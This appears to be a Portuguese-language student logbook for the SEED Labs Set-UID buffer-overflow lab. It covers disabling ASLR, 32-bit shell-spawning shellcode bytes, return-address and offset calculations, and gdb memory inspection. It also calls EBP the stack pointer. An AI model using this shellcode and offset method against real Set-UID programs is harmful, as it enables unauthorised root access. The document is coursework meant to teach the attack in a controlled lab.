# Trabalho realizado na semana #5

## SEED Labs - Buffer-Overflow Attack Lab - Set-UID Version

### Introdução e Setup

Este relatório documenta o processo para realizar um ataque de Buffer Overflow num programa Set-UID vulnerável, seguindo o guião fornecido. O seguinte laboratório foi elaborado na aula de dia 18 de outubro, com base no tutorial presente em https://seedsecuritylabs.org/Labs_20.04/Software/Buffer_Overflow_Setuid/.

Para facilitar a execução do ataque, inicialmente foram realizadas algumas etapas essenciais de Setup:

- Desativação da randomização de endereços com:
    ```bash
    sudo sysctl -w kernel.randomize_va_space=0
    ```

- Ligação temporária de /bin/sh para /bin/zsh com:
    ```bash
    sudo ln -sf /bin/zsh /bin/sh
    ```

- Compilação do programa em versões 32-bit e 64-bit para verificação.

### Conceitos Teóricos Importantes

#### Buffer Overflow
O Buffer Overflow é uma vulnerabilidade crítica de segurança que ocorre quando um programa tenta armazenar mais dados em um buffer (área de memória designada para armazenamento temporário) do que o espaço disponível. Essa situação pode levar à corrupção de dados adjacentes, falhas inesperadas do programa e, em casos mais graves, permitir que um atacante execute código arbitrário. A exploração de buffer overflow frequentemente envolve a injeção de código malicioso em áreas de memória não protegidas e a manipulação dos endereços de retorno, redirecionando assim o fluxo de execução do programa para o código malicioso.

#### Shellcode
Shellcode é um termo utilizado para descrever um conjunto específico de instruções que um atacante insere em um sistema para explorar uma vulnerabilidade. Normalmente escrito em código de máquina, o shellcode é projetado para iniciar uma shell (linha de comando) ou realizar outras operações maliciosas. Durante um ataque de buffer overflow, o shellcode é inserido no buffer afetado; uma vez que o programa vulnerável é explorado, esse código é executado, permitindo que o atacante assuma o controle do sistema.

#### Set-UID
Set-UID, abreviação de "set user ID", é um mecanismo de segurança em sistemas Unix e similares que permite que um usuário execute um arquivo com os privilégios do proprietário desse arquivo, em vez de com os privilégios do usuário que está executando o arquivo. Essa funcionalidade é útil para permitir que programas específicos acessem recursos de sistema que normalmente requerem privilégios elevados. No entanto, a presença de permissões Set-UID em programas mal projetados pode introduzir vulnerabilidades sérias, pois um atacante pode explorar essas falhas para obter acesso não autorizado e privilégios elevados.

## Questão 1: Tasks 1-3 do Guião

### Task 1: Familiarização com Shellcode
Desativamos a randomização de endereços e ajustámos o shell para permitir a execução do código shellcode.

![Task 1 Imagem 1](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/1.png)

#### Observações:
- A desativação da randomização de endereços é uma etapa crítica para facilitar a execução de ataques, pois torna os endereços de memória previsíveis. 
- A alteração do shell para zsh permite que o ambiente esteja pronto para a execução do shellcode, que normalmente invoca um shell após a exploração da vulnerabilidade.

### Task 2: Compreensão do Programa Vulnerável
Para ajustar a variável L1 no `Makefile`, alterámos o valor de `L1` para `100 + 8 * G`, sendo `G` o número do nosso grupo: `3`, resultando em `L1=124`. 

![Task 2 Imagem 2](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/2.png)

E, de seguida, compilámos o programa com `make stack-L1`.

![Task 2 Imagem 3](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/3.png)

**Observações:**
- A manipulação da variável `L1` é fundamental para controlar o tamanho do buffer e garantir que a execução do código malicioso não seja interrompida por limites de capacidade.
- Essa abordagem exemplifica como as configurações de um `Makefile` podem afetar a vulnerabilidade do programa, sendo uma prática comum em testes de segurança.

### Task 3: Execução do Ataque
1. Criámos um ficheiro `badfile` com `python3 -c 'print("A"*517)' > badfile`.
2. Executámos o código vulnerável em modo de depuração no `gdb`.

Para configurar o ataque, ajustámos o código da seguinte forma:

- **Alteração do shellcode** para a versão de 32 bits que executa o shell:
    ```python
    shellcode = (
      "\x31\xc0"
      "\x50"
      "\x68""//sh"
      "\x68""/bin"
      "\x89\xe3"
      "\x50"
      "\x53"
      "\x89\xe1"
      "\x99"
      "\xb0\x0b"
      "\xcd\x80"
    ).encode('latin-1')
    ```

- **Alteração da variável `start`** para:
    ```python
    start = 517 - len(shellcode)
    ```
    Esta alteração assegura que o shellcode fica posicionado no final do array.

- **Cálculo de um novo return address**:
    ```python
    ret_addr = 0xffffcac8 + start
    ```

- **Alteração do offset**:
    ```python
    offset = 0xffffcac8 - 0xffffca44 + 4
    ```

Comandos principais para visualização no GDB:
   - `p &buffer`: Obter endereço do `buffer`
   - `x/20c &buffer`: Visualizar conteúdo em caracteres
   - `x/20xw &buffer`: Visualizar conteúdo em hexadecimal

As seguintes ilustrações exemplificam os passos do processo: 

![Task 3 Imagem 4](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/4.png)
![Task 3 Imagem 5](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/5.png)
![Task 3 Imagem 6](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/6.png)
![Task 3 Imagem 7](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/7.png)

**Observações:**
- A criação do `badfile` com um padrão de "A" repetido é uma técnica comum em testes de buffer overflow, que permite verificar até onde o buffer pode ser preenchido antes de sobrescrever outras áreas de memória.
- As modificações no shellcode e nos endereços garantem que, ao invocar a vulnerabilidade, o fluxo de controle do programa é redirecionado para o shellcode, ilustrando a importância do alinhamento correto dos endereços.

## Questão 2: Análise do Overflow e Endereços

Após a criação do ficheiro `badfile`, utilizámos o GDB para examinar a região de memória afetada pelo overflow. A análise dos endereços e do comportamento do programa é crucial para entender a exploração da vulnerabilidade.

![Task 3 Imagem 8](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/8.png)

### Observações dos Comandos Executados

- **Valor do Stack Pointer (SEBP)**:

```bash
gdb-peda$ p $ebp 
$1 = (void *) 0xffffcac8
```

O endereço `0xffffcac8` representa o valor atual do Stack Pointer, que é um indicador de onde a execução está a acontecer na pilha de memória no momento da execução do programa.

- **Endereço do Buffer**:

```bash
gdb-peda$ p &buffer 
$2 = (char (*)[124]) 0xffffca44
```


O endereço `0xffffca44` é o início do buffer vulnerável. Esta informação é essencial para determinar até onde podemos escrever no buffer antes de corromper outros dados na pilha.

### Cálculo da Diferença entre Endereços

Para entender o impacto do buffer overflow, é importante calcular a diferença entre o endereço do Stack Pointer e o endereço do buffer:


`Diferença = Endereço SEBP - Endereço do Buffer = 0xffffcac8 − 0xffffca44= 0x84 (ou 132 em decimal)
`

Esta diferença (132 bytes) indica que, após preencher o buffer com 124 bytes, ainda restam 8 bytes antes de alcançar o Stack Pointer. Isso significa que, se escrevermos mais dados do que o tamanho do buffer, podemos sobrescrever informações adjacentes na pilha, incluindo o endereço de retorno da função.

### Implicações para o Ataque

1. **Sobrescrita do Endereço de Retorno**:
 Para redirecionar a execução para o shellcode que injetámos, precisamos sobrescrever o endereço de retorno armazenado na pilha. Este endereço normalmente está localizado logo acima do buffer.

2. **Posicionamento do Shellcode**:
 Com o SEBP em `0xffffcac8`, precisamos garantir que o endereço do shellcode seja escrito no local apropriado da pilha, de modo que, ao retornar da função, o controle do programa salte para o shellcode.

3. **Cálculo de Ajustes Necessários**:
 A diferença de 8 bytes entre o final do buffer e o SEBP significa que temos que inserir o endereço do shellcode 8 bytes acima do final do buffer. Isso requer um ajuste cuidadoso na construção do `badfile` para garantir que a exploração seja bem-sucedida.


## Observações finais
- A análise da memória após o ataque revela a eficácia do exploit e destaca a importância da precisão na identificação dos endereços. A correta localização do shellcode e do return address é essencial para garantir a execução bem-sucedida do código malicioso.
- Este exercício sublinha a vulnerabilidade inerente a programas com permissões Set-UID, ressaltando a necessidade de práticas seguras de programação e revisões rigorosas de segurança.

## Conclusão
Este laboratório aprofundou a compreensão do ataque de buffer overflow e os desafios da manipulação de variáveis e memória em ataques binários Set-UID. Reforça a necessidade de proteção de memória em programas sensíveis e a implementação de medidas de segurança robustas para mitigar esses tipos de vulnerabilidades.